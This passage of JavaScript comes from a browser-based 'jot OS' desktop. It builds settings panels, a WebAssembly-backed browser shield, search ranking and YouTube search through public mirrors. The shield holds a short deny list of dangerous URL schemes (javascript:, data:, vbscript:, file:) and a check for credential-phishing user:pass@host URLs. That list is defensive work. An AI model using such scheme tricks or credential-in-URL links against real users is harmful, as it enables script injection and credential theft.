      grp.appendChild(mkSettingRow(tr('lblShowDate'), tr('lblShowDateHint'), mkSwitch(osSettings.showDate, v => { osSettings.showDate = v; applyOsSettings(true); }, tr('lblShowDate'))));
      panel.appendChild(grp);
    } else if (settingsActiveTab === 'appearance') {
      panel.appendChild(mkHead(tr('secAppear'), tr('secAppearSub')));
      const themeGrp = document.createElement('div');
      themeGrp.className = 'set-group';
      const thGrid = document.createElement('div');
      thGrid.className = 'set-theme-grid';
      const themeMeta = [
        { id: 'obsidian', name: 'Obsidian', sub: 'Amber · Teal' },
        { id: 'monolith', name: 'Monolith AI', sub: 'Cold · Ice' },
        { id: 'ember',    name: 'Ember',    sub: 'Coral · Gold' },
        { id: 'slate',    name: 'Slate',    sub: 'Cobalt · Mint' },
        { id: 'deepsea',  name: 'Deepsea',  sub: 'Cyan · Azure' },
      ];
      for (const tm of themeMeta) {
        const card = document.createElement('button');
        card.type = 'button';
        card.dataset.themePick = tm.id;
        card.className = 'set-theme-card' + (osSettings.theme === tm.id ? ' on' : '');
        card.innerHTML = '<div class="set-swatch set-sw-' + tm.id + '"></div><b></b><small></small>';
        card.querySelector('b').textContent = tm.name;
        card.querySelector('small').textContent = tm.sub;
        card.onclick = () => { osSettings.theme = tm.id; applyOsSettings(true); };
        thGrid.appendChild(card);
      }
      themeGrp.appendChild(thGrid);
      panel.appendChild(themeGrp);

      const grp = document.createElement('div');
      grp.className = 'set-group';
      grp.appendChild(mkSettingRow(
        tr('lblWall'), isJa ? 'デスクトップ背景のグリッドやパターンを選択します。' : 'Choose desktop background geometry.',
        mkSeg([
          { value: 'grid', label: isJa ? 'グリッド' : 'Grid' },
          { value: 'dots', label: isJa ? 'ドット' : 'Dots' },
          { value: 'aurora', label: isJa ? 'オーロラ' : 'Aurora' },
          { value: 'solid', label: isJa ? '単色' : 'Solid' },
        ], osSettings.wallpaper, v => { osSettings.wallpaper = v; applyOsSettings(true); })
      ));
      grp.appendChild(mkSettingRow(
        tr('lblScale'), tr('lblScaleHint'),
        mkSeg([
          { value: 92, label: '92%' },
          { value: 100, label: '100%' },
          { value: 110, label: '110%' },
        ], osSettings.uiScale, v => { osSettings.uiScale = v; applyOsSettings(true); })
      ));
      grp.appendChild(mkSettingRow(
        tr('lblMotion'), tr('lblMotionHint'),
        mkSwitch(osSettings.reduceMotion, v => { osSettings.reduceMotion = v; applyOsSettings(true); }, tr('lblMotion'))
      ));
      panel.appendChild(grp);
    } else if (settingsActiveTab === 'graphics') {
      panel.appendChild(mkHead(tr('secGfx'), tr('secGfxSub')));
      const grp = document.createElement('div');
      grp.className = 'set-group';
      grp.appendChild(mkSettingRow(
        tr('lblGpu'), tr('lblGpuHint'),
        mkSwitch(osSettings.gpuDefault, v => {
          osSettings.gpuDefault = v;
          for (const sl of slots) {
            if (sl.state > 0) {
              sl.gpuEnabled = v;
              if (sl._syncGpuVis) sl._syncGpuVis();
            }
          }
          applyOsSettings(true);
          notify(v ? '⚡ GPU HDR Renderer enabled by default' : 'CPU Software Framebuffer set as default', 'ok');
        }, tr('lblGpu'))
      ));

      const a = sys() ? sys().getAudioState() : { volume: 78, muted: true, outputs: [], sinkId: '', sinkSupported: false };
      const volWrap = document.createElement('div');
      volWrap.className = 'set-vol-wrap';
      const slider = document.createElement('input');
      slider.type = 'range'; slider.min = '0'; slider.max = '100'; slider.value = String(a.volume);
      const valLbl = document.createElement('span');
      valLbl.className = 'set-vol-val';
      valLbl.textContent = a.muted ? tr('muted') : (a.volume + '%');
      const muteBtn = document.createElement('button');
      muteBtn.type = 'button'; muteBtn.className = 'xs';
      muteBtn.textContent = a.muted ? tr('unmute') : tr('mute');
      slider.oninput = () => {
        if (!sys()) return;
        const st = sys().setVolume(slider.value);
        valLbl.textContent = st.muted ? tr('muted') : (st.volume + '%');
        muteBtn.textContent = st.muted ? tr('unmute') : tr('mute');
        renderVolumeUi();
      };
      muteBtn.onclick = () => {
        if (!sys()) return;
        const nextMuted = !sys().getAudioState().muted;
        sys().setMuted(nextMuted);
        renderVolumeUi();
        renderSettingsWindow();
      };
      volWrap.append(slider, valLbl, muteBtn);
      grp.appendChild(mkSettingRow(tr('lblVol'), '44.1 kHz Studio Audio Bus (EQ + Hall Reverb + Limiter)', volWrap));

      const sinkSel = document.createElement('select');
      sinkSel.className = 'set-select';
      const outs = (Array.isArray(a.outputs) && a.outputs.length) ? a.outputs : [{ deviceId: '', label: 'System Default Output' }];
      for (const o of outs) sinkSel.appendChild(Object.assign(document.createElement('option'), { value: o.deviceId, textContent: o.label }));
      sinkSel.value = a.sinkId || '';
      sinkSel.disabled = !a.sinkSupported;
      sinkSel.onchange = async () => {
        if (!sys()) return;
        const r = await sys().setAudioOutput(sinkSel.value);
        notify(r.ok ? '🎧 Audio output switched' : ('Audio output: ' + r.reason), r.ok ? 'ok' : '');
      };
      grp.appendChild(mkSettingRow(tr('lblOutput'), tr('lblOutputHint'), sinkSel));
      panel.appendChild(grp);

      const actRow = document.createElement('div');
      actRow.className = 'set-actions';
      const devBtn = document.createElement('button');
      devBtn.type = 'button'; devBtn.className = 'xs ic-btn';
      devBtn.innerHTML = icUi('cpu', 13) + '<span></span>';
      devBtn.querySelector('span').textContent = tr('btnOpenDev');
      devBtn.onclick = () => openApp('devices');
      actRow.appendChild(devBtn);
      panel.appendChild(actRow);
    } else if (settingsActiveTab === 'security') {
      panel.appendChild(mkHead(tr('secSec'), tr('secSecSub')));
      const grp = document.createElement('div');
      grp.className = 'set-group';
      grp.appendChild(mkSettingRow(tr('lblAutoSave'), tr('lblAutoSaveHint'), mkSwitch(osSettings.autoSaveVault, v => { osSettings.autoSaveVault = v; applyOsSettings(v); }, tr('lblAutoSave'))));
      grp.appendChild(mkSettingRow(tr('lblStrictShield'), tr('lblStrictShieldHint'), mkSwitch(osSettings.browserStrictShield, v => { osSettings.browserStrictShield = v; applyOsSettings(true); }, tr('lblStrictShield'))));
      const vRow = document.createElement('div');
      vRow.className = 'set-row';
      vRow.innerHTML = '<div class="set-row-info"><b>SHA-256 Vault Status</b><span id="set-vault-meta"></span></div>';
      vRow.querySelector('#set-vault-meta').textContent = lastVaultInfo.verified
        ? ('SEALED · ' + lastVaultInfo.sha256.slice(0, 24) + '… · ' + Object.keys(vfs).length + ' files')
        : ('Ready to seal · ' + Object.keys(vfs).length + ' files in /home');
      grp.appendChild(vRow);

      const acts = document.createElement('div');
      acts.className = 'set-actions';
      const bSave = document.createElement('button'); bSave.type = 'button'; bSave.className = 'primary xs ic-btn';
      bSave.innerHTML = icUi('lock', 12) + '<span></span>'; bSave.querySelector('span').textContent = tr('btnSaveNow');
      bSave.onclick = async () => { await saveVault(false); renderSettingsWindow(); };
      const bTamper = document.createElement('button'); bTamper.type = 'button'; bTamper.className = 'xs ic-btn';
      bTamper.innerHTML = icUi('shield-ok', 12) + '<span></span>'; bTamper.querySelector('span').textContent = tr('btnTamper');
      bTamper.onclick = async () => { await tamperVaultAudit(); renderSettingsWindow(); };
      const bReset = document.createElement('button'); bReset.type = 'button'; bReset.className = 'ghost xs ic-btn';
      bReset.innerHTML = icUi('rotate-ccw', 12) + '<span></span>'; bReset.querySelector('span').textContent = tr('btnReset');
      bReset.onclick = () => { osSettings = DEFAULT_OS_SETTINGS(); applyOsSettings(true); notify(tr('resetDone'), 'ok'); };
      acts.append(bSave, bTamper, bReset);
      grp.appendChild(acts);
      panel.appendChild(grp);
    } else {
      panel.appendChild(mkHead(tr('secAbout'), tr('secAboutSub')));
      const brandHero = document.createElement('div');
      brandHero.className = 'set-brand-hero';
      const logoSvg = window.jotIcons && window.jotIcons.brandOsLogo ? window.jotIcons.brandOsLogo('set-brand-logo') : '';
      brandHero.innerHTML = logoSvg + '<span class="dim xs-note">Zero-LLVM · Formally Verified Silicon Synthesis OS</span>';
      panel.appendChild(brandHero);
      const hw = lastHwProbe;
      const kvs = [
        ['OS Edition', 'jot OS 4.16 · Pure-.jots Desktop'],
        ['Verifier TCB', 'JOT-WASM-CERT/1 (Zero-Trust)'],
        ['Kernel Digest', dk ? dk.word(DW.digest).toString(16).padStart(16, '0') : 'pending'],
        ['Active Theme / Locale', osSettings.theme + ' · ' + osSettings.lang.toUpperCase() + ' · ' + resolvedTimeZone()],
        ['Hardware GPU', hw ? cleanGpuName(hw.display.gpu.renderer) : 'Probing…'],
        ['Active AI Engine', formatAiLabel()],
        ['Workspace Vault', lastVaultInfo.verified ? (lastVaultInfo.sha256.slice(0, 16) + '…') : 'Unsealed'],
        ['Installed Packages', Array.from(installedPkgIds).join(', ') || 'none'],
      ];
      const grid = document.createElement('div');
      grid.className = 'set-about-grid';
      for (const [k, v] of kvs) {
        const box = document.createElement('div');
        box.className = 'set-about-kv';
        const sp = document.createElement('span'); sp.textContent = k;
        const b = document.createElement('b'); b.textContent = v;
        box.append(sp, b);
        grid.appendChild(box);
      }
      panel.appendChild(grid);
    }
  }

  // ---- 7. Fast & Safe Wasm-Shielded Multi-Tab jot Browser (Phase 4.16C · GitHub Pages Ready) -------------------
  const SHIELD_MAGIC = 5354586449852009521n; // "JOTSHLD1"
  const SHIELD_VERDICT_NAMES = ['SAFE_WEB', 'SAFE_JOT_INTERNAL', 'SAFE_LOCAL_VFS', 'BLOCKED_PROTOCOL', 'BLOCKED_CRED_PHISH'];

  async function ensureWebShield() {
    if (webShield) return webShield;
    const bytes = await fetch('./jot_browser_shield.wasm').then(r => {
      if (!r.ok) throw new Error('HTTP ' + r.status + ' loading jot_browser_shield.wasm');
      return r.arrayBuffer();
    });
    const { instance } = await WebAssembly.instantiate(bytes, {});
    const x = instance.exports;
    const inAt = x['region.In'].value;
    const outAt = x['region.Out'].value;
    const stAt = x['region.Stats'].value;
    const mem = new Uint8Array(x.memory.buffer);
    const dv = new DataView(x.memory.buffer);
    const call = (cmd, len) => BigInt.asUintN(64, x.jot_browser_shield(BigInt(cmd), BigInt(len), inAt, outAt, stAt));
    const stat = k => Number(dv.getBigUint64(stAt + k * 8, true));
    webShield = {
      bytes: bytes.byteLength,
      checkUrl(rawUrl) {
        const b = enc.encode(String(rawUrl || '')).subarray(0, 4096);
        mem.set(b, inAt);
        const t0 = performance.now();
        const v = Number(call(1, b.length));
        const execUs = Math.max(1, Math.round((performance.now() - t0) * 1000));
        const magicOk = dv.getBigUint64(stAt + 8 * 8, true) === SHIELD_MAGIC;
        return {
          verdict: v,
          kind: SHIELD_VERDICT_NAMES[v] || 'UNKNOWN',
          blocked: v === 3 || v === 4,
          reason: v === 3 ? 'Dangerous protocol or control byte blocked (javascript:/data:/vbscript:/file:)'
            : v === 4 ? 'Credential-phishing URL authority (user:pass@host) blocked' : '',
          execUs, magicOk,
        };
      },
      sanitizeHtml(rawHtml) {
        const b = enc.encode(String(rawHtml || '')).subarray(0, 65535);
        mem.set(b, inAt);
        const t0 = performance.now();
        const outLen = Number(call(2, b.length));
        const cleanText = dec.decode(mem.subarray(outAt, outAt + Math.min(65535, outLen))).trim();
        const bytesIn = stat(1), bytesOut = stat(2), scriptsStripped = stat(3), embedsStripped = stat(4), handlersStripped = stat(5), tagsSeen = stat(6);
        const magicOk = dv.getBigUint64(stAt + 8 * 8, true) === SHIELD_MAGIC;
        const titleLen = Number(call(3, b.length));
        const title = titleLen > 0 ? dec.decode(mem.subarray(outAt, outAt + Math.min(255, titleLen))).trim() : '';
        const execUs = Math.max(1, Math.round((performance.now() - t0) * 1000));
        return { title, cleanText, bytesIn, bytesOut, scriptsStripped, embedsStripped, handlersStripped, tagsSeen, execUs, magicOk };
      },
    };
    return webShield;
  }

  function normalizeBrowserInput(raw) {
    const s = String(raw || '').trim();
    if (!s) return { url: 'jot://home', isSearch: false, query: '' };
    if (/^(jot:|vfs:|javascript:|data:|vbscript:|file:|https?:)/i.test(s) || s.startsWith('/home/')) {
      return { url: s, isSearch: false, query: '' };
    }
    if (/^[a-z0-9-]+(\.[a-z0-9-]+)+(\/.*)?$/i.test(s) && !/\s/.test(s)) {
      return { url: 'https://' + s, isSearch: false, query: '' };
    }
    return { url: 'jot://search?q=' + encodeURIComponent(s), isSearch: true, query: s };
  }

  const BROWSER_NO_IFRAME_HOSTS = new Set(['github.com', 'news.ycombinator.com', 'x.com', 'twitter.com', 'reddit.com', 'www.reddit.com', 'google.com', 'www.google.com', 'www.youtube.com', 'youtube.com']);

  const SITE_DIRECTORY = [
    { keys: ['youtube', 'yt', 'ユーチューブ', '動画'], badge: 'yt', tag: 'VIDEO', title: 'YouTube', desc: 'Watch videos directly in jot Browser (paste any YouTube URL/ID) or search YouTube.', url: 'https://www.youtube.com', extOnly: false },
    { keys: ['github', 'git', 'ギットハブ'], badge: 'gh', tag: 'CODE', title: 'GitHub — WebAssembly/spec', desc: 'Browse public GitHub repositories, source trees & READMEs directly in jot Browser.', url: 'https://github.com/WebAssembly/spec', mode: 'shield' },
    { keys: ['wikipedia', 'wiki', 'ウィキペディア'], badge: 'wiki', tag: 'ENCYCLOPEDIA', title: 'Wikipedia (日本語)', desc: 'Free online encyclopedia — opens directly in Live view with optional Wasm Shield reader.', url: 'https://ja.wikipedia.org/wiki/WebAssembly', mode: 'live' },
    { keys: ['openstreetmap', 'map', '地図', 'マップ'], badge: 'wiki', tag: 'MAP', title: 'OpenStreetMap Live', desc: 'Interactive world map running inside a sandboxed Live frame.', url: 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', mode: 'live' },
    { keys: ['hacker news', 'hn', 'ニュース'], badge: '', tag: 'TECH NEWS', title: 'Hacker News — Top Stories', desc: 'Live tech news feed with zero tracking scripts.', url: 'https://news.ycombinator.com', mode: 'shield' },
    { keys: ['mdn', 'javascript', 'html', 'css', 'wasm', 'webassembly'], badge: 'wiki', tag: 'DOCS', title: 'MDN Web Docs', desc: 'Web technology reference for developers.', url: 'https://developer.mozilla.org/en-US/docs/WebAssembly', mode: 'shield' },
    { keys: ['qiita', 'zenn', '技術記事'], badge: 'gh', tag: 'DEV', title: 'Zenn / Qiita', desc: 'Japanese software engineering articles.', url: 'https://zenn.dev', extOnly: true },
  ];

  function extractYouTubeStartSec(rawUrl) {
    try {
      const u = new URL(rawUrl);
      const t = u.searchParams.get('t') || u.searchParams.get('start') || '';
      if (!t) return 0;
      if (/^\d+$/.test(t)) return Number(t);
      let sec = 0;
      const hm = t.match(/(\d+)h/i), mm = t.match(/(\d+)m/i), sm = t.match(/(\d+)s/i);
      if (hm) sec += Number(hm[1]) * 3600;
      if (mm) sec += Number(mm[1]) * 60;
      if (sm) sec += Number(sm[1]);
      return sec;
    } catch { return 0; }
  }

  // ---- Federated Okapi BM25 + Multi-Signal Search Ranking Engine ----------------------------------------------
  function tokenizeSearchText(str) {
    const norm = String(str || '').normalize('NFKC').toLowerCase();
    const out = [];
    const wordRe = /[a-z0-9_+#.-]+|[\u3040-\u309f\u30a0-\u30ff\u4e00-\u9faf]+/g;
    let m;
    while ((m = wordRe.exec(norm)) !== null) {
      const w = m[0];
      out.push(w);
      // Add CJK bigrams for Japanese/Chinese substring recall
      if (/[\u3040-\u30ff\u4e00-\u9faf]/.test(w) && w.length >= 2) {
        for (let i = 0; i < w.length - 1; i++) out.push(w.slice(i, i + 2));
      }
    }
    return out;
  }

  function canonicalUrlKey(raw) {
    try {
      const u = new URL(raw);
      return (u.hostname.replace(/^www\./, '').toLowerCase() + u.pathname.replace(/\/+$/, '') + u.search).toLowerCase();
    } catch { return String(raw || '').trim().toLowerCase(); }
  }

  function rankSearchResults(query, rawDocs) {
    const qNorm = String(query || '').normalize('NFKC').toLowerCase().trim();
    const qTerms = Array.from(new Set(tokenizeSearchText(qNorm))).filter(t => t.length >= 1);

    // 1. Deduplicate by canonical URL & accumulate multi-source consensus
    const byKey = new Map();
    for (const d of rawDocs) {
      if (!d || !d.url || !/^https?:\/\//i.test(d.url)) continue;
      const key = canonicalUrlKey(d.url);
      const prev = byKey.get(key);
      if (!prev) {
        byKey.set(key, { ...d, sources: new Set([d.source || 'web']) });
      } else {
        prev.sources.add(d.source || 'web');
        if ((d.desc || '').length > (prev.desc || '').length) prev.desc = d.desc;
        if ((d.authority || 0) > (prev.authority || 0)) { prev.authority = d.authority; prev.badge = d.badge || prev.badge; prev.tag = d.tag || prev.tag; }
      }
    }
    const docs = Array.from(byKey.values());
    if (!docs.length) return [];

    // 2. Build field token lists + IDF across candidate corpus (Okapi BM25)
    const N = docs.length;
    const prepared = docs.map(d => {
      let host = '';
      try { host = new URL(d.url).hostname.replace(/^www\./, '').toLowerCase(); } catch {}
      const tToks = tokenizeSearchText(d.title || '');
      const uToks = tokenizeSearchText(host + ' ' + d.url);
      const sToks = tokenizeSearchText(d.desc || '');
      const allSet = new Set([...tToks, ...uToks, ...sToks]);
      return { d, host, tToks, uToks, sToks, allSet };
    });
    const df = new Map();
    for (const t of qTerms) {
      let c = 0;
      for (const p of prepared) if (p.allSet.has(t)) c++;
      df.set(t, c);
    }
    const avgT = Math.max(1, prepared.reduce((a, p) => a + p.tToks.length, 0) / N);
    const avgU = Math.max(1, prepared.reduce((a, p) => a + p.uToks.length, 0) / N);
    const avgS = Math.max(1, prepared.reduce((a, p) => a + p.sToks.length, 0) / N);
    const k1 = 1.2, b = 0.75;
    const bm25Field = (toks, avgLen, term, idf) => {
      let tf = 0;
      for (let i = 0; i < toks.length; i++) if (toks[i] === term) tf++;
      if (!tf) return 0;
      return idf * ((tf * (k1 + 1)) / (tf + k1 * (1 - b + b * (toks.length / avgLen))));
    };

    // 3. Score each candidate: BM25F + exact-phrase/domain boost + authority prior + consensus
    for (const p of prepared) {
      let bm25 = 0;
      for (const t of qTerms) {
        const n_q = df.get(t) || 0;
        const idf = Math.log(1 + (N - n_q + 0.5) / (n_q + 0.5));
        bm25 += 3.0 * bm25Field(p.tToks, avgT, t, idf);
        bm25 += 2.2 * bm25Field(p.uToks, avgU, t, idf);
        bm25 += 1.0 * bm25Field(p.sToks, avgS, t, idf);
      }
      const titleLow = (p.d.title || '').normalize('NFKC').toLowerCase();
      if (qNorm && titleLow === qNorm) bm25 *= 1.85;
      else if (qNorm && titleLow.includes(qNorm)) bm25 *= 1.35;
      if (qNorm && p.host && (p.host === qNorm + '.com' || p.host.startsWith(qNorm + '.'))) bm25 += 5.5;
      const consensus = (p.d.sources.size - 1) * 1.6;
      const prior = Number(p.d.authority || 0);
      p.d.score = Number((bm25 + consensus + prior).toFixed(2));
      p.d.domain = p.host;
    }
    docs.sort((a, b) => b.score - a.score);
    return docs.slice(0, 14);
  }

  const webSearchCache = new Map(); // q -> { ts, items }
  const ytSearchCache = new Map();  // q -> { ts, videos }

  async function fetchWikidataOfficialSites(q, lang) {
    try {
      const sUrl = 'https://www.wikidata.org/w/api.php?action=wbsearchentities&origin=*&format=json&limit=3&language=' + lang + '&uselang=' + lang + '&search=' + encodeURIComponent(q);
      const sData = await fetchWithTimeout(sUrl, 1600).then(r => r.ok ? r.json() : null);
      const hits = (sData && Array.isArray(sData.search)) ? sData.search : [];
      if (!hits.length) return [];
      const ids = hits.map(h => h.id).join('|');
      const eUrl = 'https://www.wikidata.org/w/api.php?action=wbgetentities&origin=*&format=json&props=claims|labels|descriptions&languages=' + lang + '|en&ids=' + encodeURIComponent(ids);
      const eData = await fetchWithTimeout(eUrl, 1600).then(r => r.ok ? r.json() : null);
      const ents = (eData && eData.entities) || {};
      const out = [];
      for (const h of hits) {
        const ent = ents[h.id];
        const p856 = ent && ent.claims && ent.claims.P856;
        const officialUrl = p856 && p856[0] && p856[0].mainsnak && p856[0].mainsnak.datavalue && p856[0].mainsnak.datavalue.value;
        if (officialUrl && /^https?:\/\//i.test(officialUrl)) {
          const isYt = /youtube\.com/i.test(officialUrl);
          out.push({
            source: 'wikidata',
            badge: isYt ? 'yt' : '',
            tag: isYt ? 'OFFICIAL · VIDEO' : 'OFFICIAL SITE',
            title: h.label || q,
            desc: h.description || ('Official website for ' + (h.label || q)),
            url: officialUrl,
            authority: 7.5,
          });
        }
      }
      return out;
    } catch { return []; }
  }

  function renderHighlightedSnippet(parent, text, query) {
    const terms = Array.from(new Set(tokenizeSearchText(query))).filter(t => t.length >= 2).slice(0, 6);
    const s = String(text || '');
    if (!terms.length || !s) { parent.textContent = s; return; }
    const esc = terms.map(t => t.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')).sort((a, b) => b.length - a.length);
    const re = new RegExp('(' + esc.join('|') + ')', 'ig');
    let last = 0, m;
    while ((m = re.exec(s)) !== null) {
      if (m.index > last) parent.appendChild(document.createTextNode(s.slice(last, m.index)));
      const mk = document.createElement('mark'); mk.textContent = m[0]; parent.appendChild(mk);
      last = re.lastIndex;
    }
    if (last < s.length) parent.appendChild(document.createTextNode(s.slice(last)));
  }

  const YT_CATEGORIES = [
    { id: 'featured', label: 'Featured', q: 'WebAssembly demo' },
    { id: 'music',    label: 'Music & Lo-Fi', q: 'lofi hip hop beats' },
    { id: 'jp',       label: '日本語 / JP', q: 'ゲーム開発 プログラミング' },
    { id: 'gamedev',  label: 'Game Dev & 3D', q: 'indie game engine 3d' },
    { id: 'systems',  label: 'Systems & OS', q: 'operating system from scratch' },
    { id: 'history',  label: '⏱ History', q: '' },
    { id: 'saved',    label: '★ Saved', q: '' },
  ];

  function formatYtDuration(sec) {
    const n = Number(sec);
    if (!Number.isFinite(n) || n <= 0) return '';
    const h = Math.floor(n / 3600), m = Math.floor((n % 3600) / 60), s = Math.floor(n % 60);
    return h > 0 ? (h + ':' + String(m).padStart(2, '0') + ':' + String(s).padStart(2, '0')) : (m + ':' + String(s).padStart(2, '0'));
  }

  function formatYtViews(views) {
    const n = Number(views);
    if (!Number.isFinite(n) || n <= 0) return '';
    if (n >= 1000000) return (n / 1000000).toFixed(1).replace(/\.0$/, '') + 'M views';
    if (n >= 1000) return Math.round(n / 1000) + 'K views';
    return n + ' views';
  }

  async function fetchWithTimeout(url, ms = 5500) {
    const ac = new AbortController();
    const timer = setTimeout(() => ac.abort(), ms);
    try { return await fetch(url, { signal: ac.signal }); }
    finally { clearTimeout(timer); }
  }

  async function discoverInvidiousCorsInstances() {
    if (Array.isArray(ytCorsInvCache)) return ytCorsInvCache;
    const seeds = ['https://yt.chocolatemoo53.com'];
    try {
      const r = await fetchWithTimeout('https://api.invidious.io/instances.json?sort_by=health', 4000);
      if (r.ok) {
        const list = await r.json();
        if (Array.isArray(list)) {
          for (const row of list) {
            const meta = row && row[1];
            if (meta && meta.api && meta.cors && typeof meta.uri === 'string' && meta.uri.startsWith('https://')) {
              const uri = meta.uri.replace(/\/+$/, '');
              if (!seeds.includes(uri)) seeds.push(uri);
            }
          }
        }
      }
    } catch {}
    ytCorsInvCache = seeds.slice(0, 4);
    return ytCorsInvCache;
  }

  async function resolveYouTubeMeta(videoId) {
    try {
      const r = await fetch('https://noembed.com/embed?url=' + encodeURIComponent('https://www.youtube.com/watch?v=' + videoId));
      if (!r.ok) return null;
      const d = await r.json();
      if (d && d.title) return { id: videoId, title: d.title, author: d.author_name || 'YouTube' };
    } catch {}
    return null;
  }

  function recordYtHistory(video) {
    if (!video || !video.id) return;
    ytHistory = [{ id: video.id, title: video.title || ('YouTube · ' + video.id), author: video.author || 'YouTube', duration: video.duration || '', ts: Date.now() }, ...ytHistory.filter(v => v.id !== video.id)].slice(0, 24);
    if (lastVaultInfo.verified) saveVault(true).catch(() => {});
  }

  async function searchYouTubeVideos(query) {
    const q = String(query || '').trim();
    if (!q) return [];
    const cacheKey = q.toLowerCase();
    const cached = ytSearchCache.get(cacheKey);
    if (cached && (Date.now() - cached.ts) < 300000) return cached.videos;

    let apiKey = '';
    try { apiKey = (sessionStorage.getItem('jot_os_yt_api_key') || '').trim(); } catch {}
    // 1. Optional BYOK YouTube Data API v3
    if (apiKey) {
      try {
        const u = 'https://www.googleapis.com/youtube/v3/search?part=snippet&type=video&maxResults=20&q=' + encodeURIComponent(q) + '&key=' + encodeURIComponent(apiKey);
        const r = await fetchWithTimeout(u, 4500);
        if (r.ok) {
          const d = await r.json();
          if (Array.isArray(d.items) && d.items.length) {
            const vids = d.items.map(it => ({
              id: it.id && it.id.videoId,
              title: (it.snippet && it.snippet.title) || 'Video',
              author: (it.snippet && it.snippet.channelTitle) || 'YouTube',
              duration: '',
              meta: 'YouTube Data API',
            })).filter(v => v.id);
            ytSearchCache.set(cacheKey, { ts: Date.now(), videos: vids });
            return vids;
          }
        }
      } catch {}
    }

    // 2. Parallel Race: Piped CORS + Invidious CORS (whichever responds first with real videos wins!)
    const fetchPiped = async () => {
      const r = await fetchWithTimeout('https://api.piped.private.coffee/search?q=' + encodeURIComponent(q) + '&filter=videos', 3800);
      if (!r.ok) throw new Error('piped ' + r.status);
      const d = await r.json();
      const items = Array.isArray(d && d.items) ? d.items : [];
      const seen = new Set(), out = [];
      for (const it of items) {
        const rawUrl = String(it.url || '');
        const m = rawUrl.match(/[?&]v=([a-zA-Z0-9_-]{11})/) || rawUrl.match(/\/([a-zA-Z0-9_-]{11})(?:$|[/?])/);
        const vid = m ? m[1] : '';
        if (!vid || seen.has(vid)) continue;
        seen.add(vid);
        out.push({
          id: vid, title: it.title || ('YouTube · ' + vid),
          author: [it.uploaderName || 'YouTube', formatYtViews(it.views), it.uploadedDate || ''].filter(Boolean).join(' · '),
          duration: formatYtDuration(it.duration), meta: 'YouTube Live',
        });
        if (out.length >= 20) break;
      }
      if (!out.length) throw new Error('piped empty');
      return out;
    };

    const fetchInvidious = async base => {
      const r = await fetchWithTimeout(base + '/api/v1/search?q=' + encodeURIComponent(q) + '&type=video', 3800);
      if (!r.ok) throw new Error('inv ' + r.status);
      const items = await r.json();
      if (!Array.isArray(items) || !items.length) throw new Error('inv empty');
      const seen = new Set(), out = [];
      for (const it of items) {
        const vid = it && typeof it.videoId === 'string' ? it.videoId : '';
        if (!vid || seen.has(vid)) continue;
        seen.add(vid);
        out.push({
          id: vid, title: it.title || ('YouTube · ' + vid),
          author: [it.author || 'YouTube', formatYtViews(it.viewCount), it.publishedText || ''].filter(Boolean).join(' · '),
          duration: formatYtDuration(it.lengthSeconds), meta: 'YouTube Live',
        });
        if (out.length >= 20) break;
      }
      if (!out.length) throw new Error('inv empty');
      return out;
    };

    try {
      const winner = await Promise.any([fetchPiped(), fetchInvidious('https://yt.chocolatemoo53.com')]);
      ytSearchCache.set(cacheKey, { ts: Date.now(), videos: winner });
      return winner;
    } catch {}

    // 3. Resilient fallback via HN Algolia curated YouTube links
    try {
      const u = 'https://hn.algolia.com/api/v1/search?hitsPerPage=30&query=' + encodeURIComponent('youtube.com/watch ' + q);
      const d = await fetchWithTimeout(u, 3000).then(r => r.ok ? r.json() : null);
      const seen = new Set(), out = [];
      for (const h of ((d && d.hits) || [])) {
        const vid = extractYouTubeId(h.url || '');
        if (!vid || seen.has(vid)) continue;
        seen.add(vid);
        out.push({
          id: vid, title: h.title || ('YouTube · ' + vid),
          author: (h.points || 0) + ' pts · HN Curated', duration: '', meta: (h.num_comments || 0) + ' comments',
        });
        if (out.length >= 16) break;
      }
      if (out.length) ytSearchCache.set(cacheKey, { ts: Date.now(), videos: out });
      return out;
    } catch { return []; }
  }

  function extractYouTubeId(rawUrl) {
    try {
      const u = new URL(rawUrl);
      const h = u.hostname.replace(/^www\./, '').toLowerCase();
      if (h === 'youtu.be') return u.pathname.slice(1).split('/')[0] || '';
      if (h === 'youtube.com' || h === 'm.youtube.com' || h === 'youtube-nocookie.com') {
        if (u.pathname === '/watch') return u.searchParams.get('v') || '';
        const m = u.pathname.match(/^\/(embed|shorts|live)\/([a-zA-Z0-9_-]{6,})/);
        if (m) return m[2];
      }
    } catch {}
    return '';
  }

  function cleanShieldMarkdown(text) {
    return String(text || '')
      .replace(/\r\n/g, '\n')
      .split('\n')
      .map(l => l.trimEnd())
      .filter(l => !/^[-•]\s*$/.test(l.trim()))
      .join('\n')
      .replace(/\n{3,}/g, '\n\n')
      .trim();
  }

  function defaultModeForUrl(url) {
    if (!url || url.startsWith('jot://') || url.startsWith('/home/')) return 'shield';
    if (extractYouTubeId(url)) return 'live';
    if (osSettings.browserStrictShield) return 'shield';
    try {
      const h = new URL(url).hostname.toLowerCase();
      if (BROWSER_NO_IFRAME_HOSTS.has(h)) return 'shield';
      return 'live';
    } catch {
      return 'shield';
    }
  }

  function createBrowserTab(url = 'jot://home', mode = '') {
    const tab = {
      id: ++browserTabSeq,
      url,
      mode: mode || defaultModeForUrl(url),
      title: url === 'jot://home' ? 'Start Page' : url,
      icon: '🌐',
      history: [],
      histIdx: -1,
      loading: false,
      shieldStat: null,
      content: null,
    };
    browserTabs.push(tab);
    activeBrowserTabId = tab.id;
    return tab;
  }

  function activeBrowserTab() {
    return browserTabs.find(t => t.id === activeBrowserTabId) || browserTabs[0] || null;
  }

  async function navigateBrowserTab(tab, rawInput, pushHist = true, forceMode = '') {
    if (!tab) return;
    const norm = normalizeBrowserInput(rawInput);
    const url = norm.url;
    tab.url = url;
    tab.mode = forceMode || defaultModeForUrl(url);
    if (pushHist) {
      tab.history = tab.history.slice(0, tab.histIdx + 1);
      tab.history.push(url);
      tab.histIdx = tab.history.length - 1;
    }
    tab.loading = true;
    renderBrowserChrome();

    let shield = null;
    try { shield = await ensureWebShield(); } catch (e) {
      tab.loading = false;
      tab.content = { kind: 'error', title: 'Web Shield unavailable', message: e.message };
      renderBrowserWindow();
      return;
    }

    const policy = shield.checkUrl(url);
    if (policy.blocked) {
      tab.loading = false;
      tab.icon = '🛑';
      tab.title = 'Blocked by Shield';
      tab.shieldStat = { blocked: true, text: '🛑 BLOCKED · ' + policy.kind + ' · ' + policy.execUs + ' us' };
      tab.content = { kind: 'blocked', url, policy };
      renderBrowserWindow();
      return;
    }

    if (url === 'jot://home') {
      tab.loading = false;
